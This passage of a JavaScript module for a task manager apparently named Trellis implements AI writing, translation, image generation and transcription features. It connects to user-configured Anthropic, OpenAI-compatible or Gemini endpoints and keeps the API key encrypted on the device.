/* AppFlowy parity, package D: AI writer, AI fields, AI chat, AI overview in search, meeting transcripts, image generation,
 * plus settings extras (theme files, font family and text size, @person mentions). Test ids AFA-xx (test/appflowy-ai.smoke.js).
 * Clean-room: behaviour from AppFlowy's public docs, changelog and UI strings (AGPL-3.0); no AppFlowy code copied.
 *
 * Provider layer (AFA.status / AFA.ask / AFA.askJSON), in this order:
 *   1. claude.ai artifact: the host model (`CAP.sample`, the capability "Suggest steps" already uses). No key, no settings.
 *   2. Desktop / mobile apps: the bring-your-own-key adapter from js/platform.js (`window.TRELLIS_AI`, OS keychain).
 *   3. PWA, plain browser and self-hosted web builds: a user-configured Anthropic or OpenAI-compatible endpoint with the
 *      user's own key (Settings → AI). The key is encrypted on this device with a non-extractable AES-GCM key kept in
 *      IndexedDB (WebCrypto), so it is never stored in plain text, never synced and never part of a backup. The endpoint
 *      settings (no key) live in localStorage `trellis-afa-ai-v1`, also per device. With no IndexedDB / WebCrypto the key
 *      is kept in memory for this session only.
 *   Otherwise every AI control shows an "AI unavailable" state that says why and where to turn it on.
 *   When the web provider is on and the host has no model, it also becomes `CAP.sample`, so Suggest steps, Paste list,
 *   Clarify and review suggestions work in the PWA too.
 *
 *   1. AI writer (rows 134–138, 143): an AI button on the notes of every task and Reference item (Markdown, rich text and
 *      the block editor), Ctrl/Cmd+J in the notes, and "/ai " at the start of a line. Acts on the selection or the whole
 *      note: continue writing, improve, fix spelling and grammar, shorter, longer, change tone, summarise, explain,
 *      translate, ask anything, and turn into action items (become real subtasks, project tasks or Inbox tasks).
 *      Every text result can be edited, then inserted below, used to replace, retried or discarded.
 *      AFA.openWriter({text, sel, apply, title}) lets other modules (document pages) reuse it.
 *   2. AI Summary / AI Translate property types (rows 111, 112) registered into PROP_TYPES (js/appflowy-db.js), filled on demand.
 *   3. AI chat (row 139): #ai-chat answers from the tasks, notes and projects you pick; context is built on this device.
 *   4. AI overview in search (row 142).
 *   5. Meeting notes (row 141): transcript from dictation (the claude.ai dictation capability) or, with an OpenAI-compatible
 *      endpoint, from a recorded audio attachment; AI turns it into notes and action items.
 *   6. Image generation (row 144): only with an OpenAI-compatible endpoint marked as supporting images; hidden otherwise.
 *   7. Theme files (row 152): export / import a JSON theme (mode, palette, accent, colours, font); font family and text size
 *      (rows 153, 154) per device.
 *   8. @person mentions (row 132): "@" in notes suggests people; #mentions lists every task whose notes or comments mention someone.
 * Data: AI property values are plain strings in task.cf[propId], the database module's value store (js/appflowy-db.js). */
"use strict";
const AFA = (() => {
  if (typeof window === "undefined") return {};
  const IT = (k, fb, v) => (typeof LX === "function" ? LX("afa." + k, fb, v) : String(fb).replace(/\{(\w+)\}/g, (m, n) => (v && n in v ? v[n] : m)));
  const W = window;
  const $1 = (s, r = document) => r.querySelector(s);
  const $all = (s, r = document) => [...r.querySelectorAll(s)];
  const lsGet = (k, d) => { try { const v = localStorage.getItem(k); return v == null ? d : JSON.parse(v); } catch (e) { return d; } };
  const lsSet = (k, v) => { try { if (v == null) localStorage.removeItem(k); else localStorage.setItem(k, JSON.stringify(v)); } catch (e) {} };
  const cat = (id, c) => { if (typeof W.SETTINGS_CATEGORY_OF === "object" && W.SETTINGS_CATEGORY_OF) W.SETTINGS_CATEGORY_OF[id] = c; };
  const refreshSet = () => { if (typeof W.refreshSettings === "function") W.refreshSettings(); };
  const T = { prompts: [] }; // test hooks

  /* ======================================================================
     PROVIDER LAYER
     ====================================================================== */
  const CFG_KEY = "trellis-afa-ai-v1", KEY_KEY = "trellis-afa-ai-key-v1";
  const DEF = { anthropic: { baseUrl: "https://api.anthropic.com", model: "claude-opus-5-5" }, openai: { baseUrl: "https://api.openai.com/v1", model: "" }, gemini: { baseUrl: "https://generativelanguage.googleapis.com/v1beta", model: "gemini-2.5-flash" } };
  /* Wave 9 (w9a, FULL-MINDWTR 259): timeout (s), reasoning effort ("" = provider default | low | medium | high), extra request
     parameters (a JSON object merged into every chat request body), Gemini as a named provider, model list from the endpoint. */
  const cfg = () => Object.assign({ enabled: false, provider: "anthropic", baseUrl: "", model: "", images: false, imageModel: "", sttModel: "", timeout: 60, effort: "", extra: "" }, lsGet(CFG_KEY, {}) || {});
  const setCfg = patch => { lsSet(CFG_KEY, Object.assign(cfg(), patch)); applyWeb(); };
  const isHost = () => !!(W.claude && typeof W.claude.use === "function");
  const isApp = () => !!(W.__TAURI__ && W.__TAURI__.core) || !!(W.Capacitor && typeof W.Capacitor.isNativePlatform === "function" && W.Capacitor.isNativePlatform());
  const capS = () => (typeof CAP !== "undefined" && CAP.sample) || null;
  const hostSample = () => { const s = capS(); return s && !s._trellisByo ? s : null; };
  const appAdapter = () => (W.TRELLIS_AI && W.TRELLIS_AI._trellisByo && !W.TRELLIS_AI._afaWeb ? W.TRELLIS_AI : null);
  const webAllowed = () => !isHost() && !isApp();

  /* ---------- the API key: AES-GCM encrypted with a non-extractable device key in IndexedDB ---------- */
  const KS = { mem: null, has: !!lsGet(KEY_KEY, null) };
  const subtle = () => (W.crypto && W.crypto.subtle) || null;
  const b64 = buf => btoa(String.fromCharCode(...new Uint8Array(buf)));
  const unb64 = s => Uint8Array.from(atob(s), c => c.charCodeAt(0));
  function idb() {
    return new Promise((res, rej) => {
      if (!W.indexedDB) return rej(new Error("no idb"));
      const r = W.indexedDB.open("trellis-afa", 1);
      r.onupgradeneeded = () => r.result.createObjectStore("keys");
      r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error);
    });
  }
  async function deviceKey() {
    if (!subtle()) throw new Error("no crypto");
    const db = await idb();
    const get = () => new Promise((res, rej) => { const q = db.transaction("keys").objectStore("keys").get("device"); q.onsuccess = () => res(q.result || null); q.onerror = () => rej(q.error); });
    let k = await get();
    if (!k) {
      k = await subtle().generateKey({ name: "AES-GCM", length: 256 }, false, ["encrypt", "decrypt"]);
      await new Promise((res, rej) => { const tx = db.transaction("keys", "readwrite"); tx.objectStore("keys").put(k, "device"); tx.oncomplete = res; tx.onerror = () => rej(tx.error); });
    }
    return k;
  }
  KS.set = async v => {
    v = String(v || "").trim();
    if (!v) { KS.mem = null; lsSet(KEY_KEY, null); KS.has = false; return "cleared"; }
    try {
      const k = await deviceKey(); const iv = W.crypto.getRandomValues(new Uint8Array(12));
      const ct = await subtle().encrypt({ name: "AES-GCM", iv }, k, new TextEncoder().encode(v));
      lsSet(KEY_KEY, { v: 1, iv: b64(iv), data: b64(ct) }); KS.mem = v; KS.has = true; return "encrypted";
    } catch (e) { KS.mem = v; lsSet(KEY_KEY, null); KS.has = true; return "memory"; }
  };
  KS.get = async () => {
    if (KS.mem) return KS.mem;
    const env = lsGet(KEY_KEY, null); if (!env) return "";
    try { const k = await deviceKey(); const pt = await subtle().decrypt({ name: "AES-GCM", iv: unb64(env.iv) }, k, unb64(env.data)); KS.mem = new TextDecoder().decode(pt); return KS.mem; }
    catch (e) { return ""; }
  };

  /* ---------- web provider (fetch; PWA / browser / self-hosted builds) ---------- */
  const err = (code, message) => Object.assign(new Error(message), { code });
  const defOf = c => DEF[c.provider] || DEF.anthropic;
  const base = c => (c.baseUrl || defOf(c).baseUrl).trim().replace(/\/+$/, "");
  const modelOf = c => c.model || defOf(c).model;
  /* fetch with the configured request timeout (Settings → AI); a timeout is its own error */
  async function timedFetch(url, init) {
    const sec = Math.max(5, +cfg().timeout || 60); const ctl = typeof AbortController !== "undefined" ? new AbortController() : null;
    const tm = ctl ? setTimeout(() => ctl.abort(), sec * 1000) : null;
    try { return await fetch(url, Object.assign({}, init, ctl ? { signal: ctl.signal } : {})); }
    catch (e) { if (ctl && ctl.signal.aborted) throw err("timeout", LX("w9a.errTimeout", "The AI provider didn't answer within {s} seconds. Try again or raise the timeout in Settings → AI.", { s: sec })); throw err("network", IT("errNet", "Couldn't reach the AI provider. Check the address and your connection.")); }
    finally { if (tm) clearTimeout(tm); }
  }
  /** The "extra request parameters" JSON object (Settings → AI), or {} when empty or not an object. */
  const extraParams = c => { try { const o = JSON.parse(c.extra || "{}"); return o && typeof o === "object" && !Array.isArray(o) ? o : {}; } catch (e) { return {}; } };
  async function postJSON(url, headers, body) {
    const r = await timedFetch(url, { method: "POST", headers: Object.assign({ "content-type": "application/json" }, headers), body: JSON.stringify(body) });
    let j = {}; try { j = await r.json(); } catch (e) {}
    if (r.status === 429) throw err("rate_limited", IT("errRate", "Too many AI requests right now. Try again in a minute."));
    if (!r.ok) throw err("http", (j.error && (j.error.message || j.error)) || IT("errHttp", "The AI provider answered with an error (HTTP {status}).", { status: r.status }));
    return j;
  }
  const toMsgs = input => (Array.isArray(input) ? input : [{ role: "user", content: String(input) }]);
  async function webText(input, o = {}) {
    const c = cfg(); const key = await KS.get(); const model = modelOf(c);
    if (!model) throw err("config", IT("errModel", "Enter a model name in Settings → AI."));
    const system = o.system || SYS; const xp = extraParams(c); const eff = ["low", "medium", "high"].includes(c.effort) ? c.effort : "";
    if (c.provider === "openai") {
      const j = await postJSON(base(c) + "/chat/completions", key ? { Authorization: "Bearer " + key } : {}, Object.assign({ model, messages: [{ role: "system", content: system }].concat(toMsgs(input)) }, eff ? { reasoning_effort: eff } : {}, xp));
      return (((j.choices || [])[0] || {}).message || {}).content || "";
    }
    if (c.provider === "gemini") {
      const gc = Object.assign({}, eff ? { thinkingConfig: { thinkingBudget: { low: 1024, medium: 8192, high: 24576 }[eff] } } : {}, xp.generationConfig || {});
      const body = Object.assign({ systemInstruction: { parts: [{ text: system }] }, contents: toMsgs(input).map(m => ({ role: m.role === "assistant" ? "model" : "user", parts: [{ text: String(m.content) }] })) }, xp, Object.keys(gc).length ? { generationConfig: gc } : {});
      const j = await postJSON(base(c) + "/models/" + encodeURIComponent(model.replace(/^models\//, "")) + ":generateContent", key ? { "x-goog-api-key": key } : {}, body);
      const cand = (j.candidates || [])[0] || {};
      if (!cand.content && j.promptFeedback && j.promptFeedback.blockReason) throw err("refusal", IT("errRefuse", "The model declined this request."));
      return ((cand.content || {}).parts || []).filter(p => !p.thought).map(p => p.text || "").join("");
    }
    const j = await postJSON(base(c) + "/v1/messages", { "x-api-key": key, "anthropic-version": "2023-06-01", "anthropic-dangerous-direct-browser-access": "true" }, Object.assign({ model, max_tokens: o.maxTokens || (eff ? 16000 : 4096), system, messages: toMsgs(input) }, eff ? { output_config: { effort: eff } } : {}, xp));
    if (j.stop_reason === "refusal") throw err("refusal", IT("errRefuse", "The model declined this request."));
    return (j.content || []).filter(b => b.type === "text").map(b => b.text).join("");
  }
  function extractJSON(s) {
    s = String(s || "").trim().replace(/^```(?:json)?\s*|\s*```$/g, "");
    try { return JSON.parse(s); } catch (e) {}
    const m = s.match(/[[{][\s\S]*[\]}]/); if (m) { try { return JSON.parse(m[0]); } catch (e) {} }
    throw err("bad_json", IT("errJson", "The AI reply wasn't in the expected format. Try again."));
  }
  const webAdapter = Object.assign((input, o = {}) => webText(input, o).then(text => ({ text, truncated: false })), {
    _trellisByo: true, _afaWeb: true,
    json: async (p, o = {}) => extractJSON(await webText(p, Object.assign({}, o, { system: "Reply with only valid JSON, no prose and no code fences." }))),
    text: (p, o) => webText(p, o),
  });
  const webOn = () => webAllowed() && cfg().enabled;
  function applyWeb() {
    if (typeof CAP === "undefined") return;
    if (webOn()) { if (!CAP.sample) CAP.sample = webAdapter; }
    else if (CAP.sample === webAdapter) CAP.sample = null;
    try { headKey = null; } catch (e) {} // eslint-disable-line no-global-assign
    if (typeof scheduleRender === "function" && typeof S !== "undefined" && S.ready) scheduleRender();
  }

  /** {ok, kind: "host"|"app"|"web"|null, label, why, images, stt} */
  function status() {
    if (hostSample()) return { ok: true, kind: "host", label: IT("stHost", "Claude, through this page") };
    if (appAdapter()) return { ok: true, kind: "app", label: IT("stApp", "Your own AI provider (set in this app)") };
    if (webOn()) { const c = cfg(); const oa = c.provider === "openai"; return { ok: true, kind: "web", label: IT("stWeb", "Your own AI provider: {name}", { name: (oa ? "OpenAI-compatible" : c.provider === "gemini" ? "Gemini" : "Anthropic") + " · " + (modelOf(c) || "?") }), images: oa && !!c.images, stt: oa }; }
    const why = isHost() ? IT("whyHost", "AI is off for this page. Allow Claude from the page's permissions, or open Trellis in claude.ai.")
      : isApp() ? IT("whyApp", "Turn on \"Use my own AI provider\" in Settings → Sync (this app's section) and add your key.")
      : IT("whyWeb", "Add an Anthropic or OpenAI-compatible endpoint and your key in Settings → AI.");
    return { ok: false, kind: null, label: IT("unavailable", "AI unavailable"), why };
  }
  const SYS = "You are the writing assistant inside Trellis, a task manager. Reply with only the requested output in Markdown, with no preamble and no closing remarks.";
  /** Text from the active model. input: a prompt string or [{role, content}] ending on a user turn. */
  async function ask(input, o = {}) {
    T.prompts.push(input);
    const st = status(); if (!st.ok) throw err("unavailable", st.why);
    const sys = o.system || SYS;
    const flat = () => Array.isArray(input) ? input.map(m => (m.role === "assistant" ? "Assistant: " : "User: ") + m.content).join("\n\n") : String(input);
    if (st.kind === "host") {
      const s = hostSample(); const opts = { modelTier: o.tier || "default", cache: false };
      const msgs = Array.isArray(input) ? input.map((m, i) => i === 0 && m.role === "user" ? { role: "user", content: sys + "\n\n" + m.content } : m) : sys + "\n\n" + input;
      if (typeof s === "function") { const r = await s(msgs, opts); return String((r && (r.text != null ? r.text : r)) || ""); }
      if (typeof s.text === "function") return String(await s.text(flat(), opts));
      const r = await s.json(sys + "\n\n" + flat() + '\n\nReply with only JSON: {"text": string}.', opts);
      return String(typeof r === "string" ? r : (r && r.text) || "");
    }
    if (st.kind === "app") return String(await appAdapter().text(flat(), { system: sys }));
    return webText(input, { system: sys });
  }
  async function askJSON(prompt, o = {}) {
    T.prompts.push(prompt);
    const st = status(); if (!st.ok) throw err("unavailable", st.why);
    if (st.kind === "host") return hostSample().json(prompt, { modelTier: o.tier || "default" });
    if (st.kind === "app") return appAdapter().json(prompt);
    return webAdapter.json(prompt);
  }
  const errText = e => (e && e.code === "not_granted" ? IT("errGrant", "AI is turned off for this page. You can allow it from the page's permissions.") : e && e.code === "rate_limited" ? IT("errRate", "Too many AI requests right now. Try again in a minute.") : (e && e.message) || IT("errAny", "Couldn't get an AI answer this time. Try again."));
  const unavailableHTML = (st = status()) => `<div class="afa-off" role="status"><strong>${esc(IT("unavailable", "AI unavailable"))}</strong><span>${esc(st.why || "")}</span>${!isHost() && !isApp() ? `<button type="button" class="btn sm" data-act="afa-settings">${esc(IT("openSettings", "Open AI settings"))}</button>` : ""}</div>`;
  ACT["afa-settings"] = () => { if (typeof closeModal === "function") closeModal(); if (S.openId && typeof closeDrawer === "function") closeDrawer(); go("settings/ai"); };

  /* ---------- image generation and transcription (OpenAI-compatible endpoints only) ---------- */
  async function generateImage(prompt) {
    const st = status(); if (!st.images) throw err("unavailable", IT("noImages", "Image generation needs an OpenAI-compatible endpoint that supports it (Settings → AI)."));
    const c = cfg(); const key = await KS.get();
    const j = await postJSON(base(c) + "/images/generations", key ? { Authorization: "Bearer " + key } : {}, { model: c.imageModel || "gpt-image-1", prompt, n: 1, size: "1024x1024" });
    const d = (j.data || [])[0] || {};
    if (d.b64_json) { const bin = unb64(d.b64_json); return new Blob([bin], { type: "image/png" }); }
    if (d.url) { const r = await fetch(d.url); return r.blob(); }
    throw err("empty", IT("errAny", "Couldn't get an AI answer this time. Try again."));
  }
  async function transcribe(blob, name) {
    const st = status(); if (!st.stt) throw err("unavailable", IT("noStt", "Transcribing recordings needs an OpenAI-compatible endpoint with speech to text."));
    const c = cfg(); const key = await KS.get(); const fd = new FormData();
    fd.append("file", blob, name || "audio.webm"); fd.append("model", c.sttModel || "whisper-1");
    const r = await timedFetch(base(c) + "/audio/transcriptions", { method: "POST", headers: key ? { Authorization: "Bearer " + key } : {}, body: fd });
    const j = await r.json().catch(() => ({})); if (!r.ok) throw err("http", (j.error && j.error.message) || IT("errHttp", "The AI provider answered with an error (HTTP {status}).", { status: r.status }));
    return String(j.text || "");
  }
  /** Model ids the configured endpoint offers (OpenAI-compatible GET /models, Anthropic GET /v1/models, Gemini GET /models). */
  async function listModels() {
    const c = cfg(); const key = await KS.get(); let url, headers = {};
    if (c.provider === "openai") { url = base(c) + "/models"; if (key) headers.Authorization = "Bearer " + key; }
    else if (c.provider === "gemini") { url = base(c) + "/models?pageSize=200"; if (key) headers["x-goog-api-key"] = key; }
    else { url = base(c) + "/v1/models?limit=100"; headers = { "x-api-key": key, "anthropic-version": "2023-06-01", "anthropic-dangerous-direct-browser-access": "true" }; }
    const r = await timedFetch(url, { headers }); const j = await r.json().catch(() => ({}));
    if (!r.ok) throw err("http", (j.error && (j.error.message || j.error)) || IT("errHttp", "The AI provider answered with an error (HTTP {status}).", { status: r.status }));
    const ids = c.provider === "gemini" ? (j.models || []).filter(m => !m.supportedGenerationMethods || m.supportedGenerationMethods.includes("generateContent")).map(m => String(m.name || "").replace(/^models\//, ""))
      : (j.data || j.models || []).map(m => typeof m === "string" ? m : m.id || m.name);
    return [...new Set(ids.filter(Boolean))].sort();
  }

  /* ======================================================================
     1. AI WRITER
     ====================================================================== */
  /* Target languages: the English name goes into the prompt; the option shows the name in the UI language (Intl.DisplayNames). */
  const LANG_CODES = { English: "en", Spanish: "es", French: "fr", German: "de", Italian: "it", Portuguese: "pt", Dutch: "nl", Polish: "pl", Russian: "ru", Ukrainian: "uk", Turkish: "tr", Arabic: "ar", Persian: "fa", Hebrew: "he", Hindi: "hi", Japanese: "ja", Korean: "ko", "Chinese (Simplified)": "zh-Hans", "Chinese (Traditional)": "zh-Hant", Swedish: "sv", Danish: "da", Finnish: "fi", Czech: "cs", Hungarian: "hu", Romanian: "ro", Greek: "el", Bulgarian: "bg", Thai: "th", Vietnamese: "vi", Indonesian: "id" };
  const LANGS = Object.keys(LANG_CODES);
  const langLabel = l => { try { const ui = document.documentElement.lang || "en"; if (/^en/.test(ui)) return l; return new Intl.DisplayNames([ui], { type: "language" }).of(LANG_CODES[l]) || l; } catch (e) { return l; } };
  const TONES = [["professional", "Professional"], ["friendly", "Friendly"], ["casual", "Casual"], ["confident", "Confident"], ["direct", "Direct"]];
  const ACTIONS = [
    ["continue", "Continue writing"], ["improve", "Improve writing"], ["fix", "Fix spelling and grammar"], ["shorter", "Make shorter"],
    ["longer", "Make longer"], ["summarize", "Summarise"], ["explain", "Explain"], ["items", "Turn into action items"],
  ];
  const WS = { target: null, action: null, result: "", items: null, busy: false, error: "", lang: lsGet("afa-lang", "English"), tone: "professional", ask: "", img: null };
  T.WS = WS;
  const ctx = tgt => (tgt && tgt.title ? `Document title: ${tgt.title}\n` : "");
  function promptFor(action, tgt, extra) {
    const t = tgt.sel ? tgt.sel.text : tgt.text; const whole = tgt.text || "";
    const body = `\n\nText:\n"""\n${t}\n"""`;
    switch (action) {
      case "continue": return `${ctx(tgt)}Continue writing the following text with one or two paragraphs that follow on naturally in the same language, voice and format. Reply with only the new text.${body}`;
      case "improve": return `${ctx(tgt)}Improve the writing of this text: clearer, better flow, same meaning, same language and Markdown structure.${body}`;
      case "fix": return `Fix the spelling, grammar and punctuation of this text. Change nothing else; keep the language and Markdown structure.${body}`;
      case "shorter": return `Make this text shorter (about half as long), keeping the key points, language and Markdown structure.${body}`;
      case "longer": return `${ctx(tgt)}Make this text longer and more detailed (about twice as long), keeping its meaning, language and Markdown structure.${body}`;
      case "tone": return `Rewrite this text in a ${extra} tone. Keep the meaning, language and Markdown structure.${body}`;
      case "summarize": return `${ctx(tgt)}Summarise this text in a few short bullet points, in the same language.${body}`;
      case "explain": return `${ctx(tgt)}Explain this text in plain words for someone new to the subject, in the same language, in a short paragraph or a few bullets.${body}`;
      case "translate": return `Translate this text into ${extra}. Keep the Markdown structure. Reply with only the translation.${body}`;
      case "ask": return `${ctx(tgt)}${tgt.sel || whole.trim() ? `Here is ${tgt.sel ? "the selected part of a note" : "a note"} for context:${body}\n\n` : ""}Request: ${extra}`;
      case "items": return `${ctx(tgt)}Read this text and list the concrete action items in it, as tasks someone can do. Each title starts with a verb and is under 90 characters. Add a due date only when the text gives one (YYYY-MM-DD; today is ${typeof today === "function" ? today() : ""}). Reply with only a JSON array of {"title": string, "due": string|null}. Reply [] when there are none.${body}`;
      default: return "";
    }
  }
  /** Open the writer. tgt: {text, sel: {start, end, text}|null, apply(newText), title, taskId?} */
  function openWriter(tgt, action) {
    WS.target = tgt; WS.action = null; WS.result = ""; WS.items = null; WS.error = ""; WS.busy = false; WS.img = null;
    renderWriter();
    if (action) run(action);
    else if (action === undefined && tgt && tgt.focusAsk) setTimeout(() => { const i = $1("#afaAsk"); if (i) i.focus(); }, 20);
  }
  const actLabel = a => { const x = ACTIONS.find(y => y[0] === a); return x ? IT("act." + a, x[1]) : a === "tone" ? IT("act.tone", "Change tone") : a === "translate" ? IT("act.translate", "Translate") : a === "ask" ? IT("act.ask", "Ask AI") : a === "image" ? IT("act.image", "Generate image") : a; };
  function writerHTML() {
    const st = status(); const tgt = WS.target || { text: "" };
    const scope = tgt.sel ? IT("scopeSel", "{count, plural, one {Selection · # character} other {Selection · # characters}}", { count: tgt.sel.text.length }) : (tgt.text || "").trim() ? IT("scopeAll", "Whole note") : IT("scopeEmpty", "Empty note: ask AI to write something");
    let h = `<h2>${esc(IT("writerTitle", "AI writer"))}</h2><p class="sub">${esc(scope)} · ${esc(st.ok ? st.label : IT("unavailable", "AI unavailable"))}</p>`;
    if (!st.ok) return h + unavailableHTML(st) + `<div class="row-btns"><button type="button" class="btn" data-act="close-modal">${esc(IT("close", "Close"))}</button></div>`;
    const hasText = !!((tgt.sel && tgt.sel.text.trim()) || (tgt.text || "").trim());
    h += `<form class="afa-ask" data-form="afa-ask"><input class="ctl" id="afaAsk" name="q" value="${esc(WS.ask)}" placeholder="${esc(IT("askPh", "Ask AI anything… (e.g. draft an agenda)"))}" aria-label="${esc(IT("act.ask", "Ask AI"))}" autocomplete="off"><button class="btn primary sm" ${WS.busy ? "disabled" : ""}>${ic("spark")}${esc(IT("act.ask", "Ask AI"))}</button></form>`;
    h += `<div class="afa-acts" role="group" aria-label="${esc(IT("actions", "AI actions"))}">${ACTIONS.map(([a]) => `<button type="button" class="btn sm ${WS.action === a ? "on" : ""}" data-act="afa-run" data-v="${a}" ${WS.busy || !hasText ? "disabled" : ""}>${esc(actLabel(a))}</button>`).join("")}
      <span class="afa-pair"><select class="ctl" id="afaTone" aria-label="${esc(IT("toneL", "Tone"))}" data-act-change="afa-tone">${TONES.map(([v, l]) => `<option value="${v}" ${WS.tone === v ? "selected" : ""}>${esc(IT("tone." + v, l))}</option>`).join("")}</select><button type="button" class="btn sm" data-act="afa-run" data-v="tone" ${WS.busy || !hasText ? "disabled" : ""}>${esc(actLabel("tone"))}</button></span>
      <span class="afa-pair"><select class="ctl" id="afaLang" aria-label="${esc(IT("langL", "Language"))}" data-act-change="afa-lang">${LANGS.map(l => `<option value="${esc(l)}" ${WS.lang === l ? "selected" : ""}>${esc(langLabel(l))}</option>`).join("")}</select><button type="button" class="btn sm" data-act="afa-run" data-v="translate" ${WS.busy || !hasText ? "disabled" : ""}>${esc(actLabel("translate"))}</button></span>
      ${st.images && (tgt.taskId || tgt.pageId) ? `<button type="button" class="btn sm" data-act="afa-run" data-v="image" ${WS.busy ? "disabled" : ""}>${esc(actLabel("image"))}</button>` : ""}</div>`;
    if (WS.busy) h += `<p class="muted afa-busy" role="status">${esc(IT("thinking", "Thinking…"))}</p>`;
    if (WS.error) h += `<p class="afa-err" role="alert">${esc(WS.error)}</p>`;
    if (WS.items) {
      const t = tgt.taskId && S.tasks[tgt.taskId];
      h += `<div class="afa-res"><div class="lbl">${esc(IT("itemsFound", "{count, plural, one {# action item} other {# action items}}", { count: WS.items.length }))}</div>${WS.items.length ? `<div class="stack afa-items">${WS.items.map((x, i) => `<label class="switch"><input type="checkbox" checked data-afa-item="${i}"><span>${esc(x.title)}${x.due ? ` <span class="chip">${esc(x.due)}</span>` : ""}</span></label>`).join("")}</div>
        <label class="lbl">${esc(IT("addAs", "Add them as"))}<select class="ctl" id="afaDest">${t ? `<option value="sub">${esc(IT("destSub", "Subtasks of “{name}”", { name: t.title.slice(0, 60) }))}</option>` : ""}${t && t.projectId && S.projects[t.projectId] ? `<option value="project">${esc(IT("destProj", "Tasks in {name}", { name: S.projects[t.projectId].name }))}</option>` : ""}<option value="inbox">${esc(IT("destInbox", "Tasks in the Inbox"))}</option></select></label>` : `<p class="muted">${esc(IT("noItems", "No action items found in this text."))}</p>`}
        <div class="row-btns"><button type="button" class="btn" data-act="afa-discard">${esc(IT("discard", "Discard"))}</button>${WS.items.length ? `<button type="button" class="btn primary" data-act="afa-items-apply">${esc(IT("createItems", "Create tasks"))}</button>` : ""}</div></div>`;
    } else if (WS.img) {
      h += `<div class="afa-res"><img class="afa-img" src="${esc(WS.img.url)}" alt="${esc(WS.img.prompt)}"><div class="row-btns"><button type="button" class="btn" data-act="afa-discard">${esc(IT("discard", "Discard"))}</button><button type="button" class="btn" data-act="afa-retry">${esc(IT("retry", "Try again"))}</button><button type="button" class="btn primary" data-act="afa-img-insert">${esc(IT("insertImg", "Attach and insert"))}</button></div></div>`;
    } else if (WS.result || WS.action) {
      if (!WS.busy) h += `<div class="afa-res"><div class="lbl">${esc(actLabel(WS.action))}</div><textarea class="ctl afa-out" id="afaResult" aria-label="${esc(IT("resultL", "AI result (you can edit it)"))}">${esc(WS.result)}</textarea>${(() => { const hs = W.TrellisSafe ? TrellisSafe.remoteImages(WS.result) : []; return hs.length ? `<p class="px-msg err rtc-warn" role="status" data-rtc-remote-img>${esc(TrellisSafe.t("aiRemote", "This text loads content from other sites ({hosts}): images, media or styles. They load, and those sites see it, whenever the text is displayed. Remove them unless you expect them.", { hosts: hs.slice(0, 4).map(h => (h === "?" ? TrellisSafe.t("aiRemoteUnknown", "an address hidden in styles") : h)).join(", ") }))}</p>` : ""; })() /* rtc (SUP-02) */}
        <div class="row-btns"><button type="button" class="btn" data-act="afa-discard">${esc(IT("discard", "Discard"))}</button><button type="button" class="btn" data-act="afa-retry">${esc(IT("retry", "Try again"))}</button>${tgt.apply ? `<button type="button" class="btn" data-act="afa-insert">${esc(IT("insert", "Insert below"))}</button>${WS.action !== "continue" && hasText ? `<button type="button" class="btn primary" data-act="afa-replace">${esc(tgt.sel ? IT("replaceSel", "Replace selection") : IT("replaceAll", "Replace note"))}</button>` : ""}` : `<button type="button" class="btn primary" data-act="afa-copy">${esc(IT("copy", "Copy"))}</button>`}</div></div>`;
    }
    return h + (WS.result || WS.items || WS.img ? "" : `<div class="row-btns"><button type="button" class="btn" data-act="close-modal">${esc(IT("close", "Close"))}</button></div>`);
  }
  function renderWriter() {
    const mw = $1("#modalWrap"); const m = mw && !mw.hidden && $1(".modal.afa-writer", mw);
    if (m) { const q = $1("#afaAsk"); if (q) WS.ask = q.value; m.innerHTML = writerHTML(); return; }
    openModal(writerHTML()); const mm = $1("#modalWrap .modal"); if (mm) mm.classList.add("afa-writer");
  }
  ACT["afa-tone"] = el => { WS.tone = el.value; };
  ACT["afa-lang"] = el => { WS.lang = el.value; lsSet("afa-lang", el.value); };
  async function run(action, extra) {
    if (!WS.target || WS.busy) return;
    const tgt = WS.target; WS.action = action; WS.result = ""; WS.items = null; WS.img = null; WS.error = ""; WS.busy = true; WS.last = [action, extra]; renderWriter();
    try {
      if (action === "image") {
        const prompt = extra || (tgt.sel ? tgt.sel.text : "") || WS.ask || tgt.title || "";
        const blob = await generateImage(prompt); WS.img = { blob, prompt, url: URL.createObjectURL(blob) };
      } else if (action === "items") {
        const arr = await askJSON(promptFor("items", tgt));
        WS.items = (Array.isArray(arr) ? arr : (arr && arr.items) || []).map(x => typeof x === "string" ? { title: x } : x).filter(x => x && typeof x.title === "string" && x.title.trim())
          .slice(0, 25).map(x => ({ title: x.title.trim().slice(0, 200), due: /^\d{4}-\d{2}-\d{2}$/.test(x.due || "") ? x.due : null }));
      } else {
        const ex = action === "tone" ? (extra || WS.tone) : action === "translate" ? (extra || WS.lang) : extra;
        WS.result = (await ask(promptFor(action, tgt, ex), { tier: action === "fix" ? "quick" : "default" })).replace(/^\s*```(?:markdown|md)?\n([\s\S]*?)\n```\s*$/, "$1").trim();
        if (!WS.result) throw err("empty", IT("errAny", "Couldn't get an AI answer this time. Try again."));
      }
    } catch (e) { WS.error = errText(e); if (!WS.result) WS.action = null; }
    WS.busy = false; if (WS.target === tgt) renderWriter();
  }
  ACT["afa-run"] = (el, e, c) => run(c.v);
  ACT["form:afa-ask"] = f => { const q = f.q.value.trim(); WS.ask = q; if (q) run("ask", q); };
  ACT["afa-retry"] = () => { const [a, x] = WS.last || []; if (a) run(a, x); };
  ACT["afa-discard"] = () => { WS.result = ""; WS.items = null; WS.img = null; WS.action = null; WS.error = ""; closeModal(); };
  ACT["afa-copy"] = () => { const v = ($1("#afaResult") || {}).value || WS.result; Promise.resolve(navigator.clipboard && navigator.clipboard.writeText(v)).then(() => toast(IT("copied", "Copied")), () => {}); };
  const outText = () => { const ta = $1("#afaResult"); return (ta ? ta.value : WS.result).replace(/\s+$/, ""); };
  function insertText(cur, tgt, out, cont) {
    const at = tgt.sel ? tgt.sel.end : cur.length; const before = cur.slice(0, at), after = cur.slice(at);
    const sep = !before.trim() ? "" : cont && !/\n$/.test(before) ? (/\s$/.test(before) ? "" : " ") : /\n\n$/.test(before) ? "" : /\n$/.test(before) ? "\n" : "\n\n";
    return before + sep + out + (after && !/^\n/.test(after) ? "\n\n" : "") + after;
  }
  ACT["afa-insert"] = () => {
    const tgt = WS.target; if (!tgt || !tgt.apply) return; const out = outText(); if (!out) return;
    const cur = tgt.current ? tgt.current() : tgt.text || "";
    tgt.apply(insertText(cur, tgt, out, WS.action === "continue")); closeModal(); toast(IT("inserted", "Inserted"));
  };
  ACT["afa-replace"] = () => {
